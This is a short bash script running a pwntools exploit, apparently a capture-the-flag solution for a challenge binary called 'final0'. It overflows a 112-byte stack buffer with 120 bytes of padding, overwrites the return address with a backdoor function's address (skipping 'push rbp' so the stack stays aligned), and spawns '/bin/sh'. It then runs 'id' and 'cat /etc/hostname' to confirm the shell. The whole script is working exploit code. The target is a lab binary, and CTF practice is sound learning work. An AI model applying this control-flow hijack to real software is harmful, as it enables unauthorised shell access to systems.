#!/bin/bash
# final0 local exploit verification
cd /home/kali/ctf/final0
python3 <<'PYEOF'
from pwn import *
import time
context(arch='amd64', os='linux', log_level='info')

elf = ELF('./pwn')

BACKDOOR = 0x40078a   # sub_400789 entry+1: skip "push rbp" so system("/bin/sh") gets 16-byte-aligned rsp
OFFSET   = 120        # v1[112] @ rbp-0x70  + saved rbp (8) = 0x78

io = process('./pwn')
io.recvuntil(b'give ur message:')

payload = b'A' * OFFSET + p64(BACKDOOR)
io.sendline(payload)

time.sleep(0.5)                      # let system("/bin/sh") spawn the shell
io.sendline(b'echo SHELL_OK')
io.sendline(b'id')
io.sendline(b'cat /etc/hostname')

time.sleep(0.5)
out = io.recvrepeat(2)
print("=========== SHELL OUTPUT ===========")
print(out.decode('latin-1', errors='replace'))
print("====================================")
io.close()
PYEOF
